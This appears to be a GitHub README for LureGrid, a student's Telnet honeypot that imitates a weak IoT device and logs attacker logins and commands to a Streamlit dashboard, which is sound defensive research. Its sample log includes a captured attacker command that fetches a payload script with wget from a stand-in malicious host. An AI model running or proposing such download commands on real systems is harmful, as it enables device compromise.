<img width="1817" height="831" alt="Screenshot 2026-06-30 115941" src="https://github.com/user-attachments/assets/6bffd26f-b70a-4558-bdc4-e6d0543f9173" />
# 🛡️ LureGrid — IoT Telnet Honeypot & Threat Intel Dashboard

LureGrid is a lightweight Telnet honeypot that simulates a vulnerable IoT device to lure, log, and analyze real-world attacker behavior. It captures login attempts, credentials, and post-login commands, then visualizes the data on a live dashboard.

## Why LureGrid?

IoT devices remain one of the most targeted attack surfaces, frequently compromised via weak default Telnet credentials (e.g. Mirai-style botnets). LureGrid acts as a decoy device — every connection attempt is real attacker reconnaissance, captured safely in an isolated environment for threat intelligence and research.

## Features

- 🪤 **Fake Telnet service** — mimics a vulnerable IoT gateway login prompt
- 📝 **Full session logging** — captures attacker IP, username/password attempts, and any commands typed after a fake "successful" login
- 🌍 **Geo-IP enrichment** — resolves attacker IPs to country/city
- 📊 **Live Streamlit dashboard** — top attacker IPs, top countries, most-tried credentials, full activity log
- 💻 **CLI tool** — start the live listener, run a demo, or print a stats summary
- 🎭 **Demo mode** — generates realistic simulated attack traffic for safe showcasing without needing live exposure

## Project Structure

```
LureGrid/
├── main.py                  # CLI entry point (--start, --demo, --stats)
├── core/
│   ├── telnet_honeypot.py   # Core honeypot listener
│   ├── db.py                 # SQLite logging & stats
│   └── geoip.py               # IP geolocation lookup
├── dashboard/
│   └── app.py                # Streamlit live dashboard
├── logs/
│   └── attacks.db            # SQLite database (auto-created)
└── requirements.txt
```

## Installation

```bash
git clone https://github.com/<your-username>/LureGrid.git
cd LureGrid
pip install -r requirements.txt
```

## Usage

**Run the demo (no real exposure, safe for showcasing):**
```bash
python main.py --demo
```

**Start the live honeypot listener:**
```bash
python main.py --start --port 2323
```
> ⚠️ For research/portfolio use only. Run in an isolated VM or sandboxed network — never expose directly to the public internet without proper isolation and legal authorization.

**View stats summary in terminal:**
```bash
python main.py --stats
```

**Launch the live dashboard:**
```bash
streamlit run dashboard/app.py
```

## Sample Output

<img width="1817" height="831" alt="Screenshot 2026-06-30 115941" src="https://github.com/user-attachments/assets/6bffd26f-b70a-4558-bdc4-e6d0543f9173" />



<img width="1797" height="878" alt="Screenshot 2026-06-30 120046" src="https://github.com/user-attachments/assets/aa561f44-ba5b-4702-8964-38ea45fa0f83" />


```
[ATTACK] 45.155.205.233 -> user='admin' pass='12345' (Russia/Moscow)
[COMMAND] 45.155.205.233 -> wget http://malicious.site/payload.sh
```

## Tech Stack

Python · sockets · SQLite · Streamlit · pandas · colorama · ip-api.com

## Disclaimer

LureGrid is built strictly for educational and authorized security research purposes. Do not deploy on networks or systems without explicit permission. The author is not responsible for misuse.

## Author

Built by Aqsa — Cyber Security & Digital Forensics student, exploring defensive security and threat intelligence.
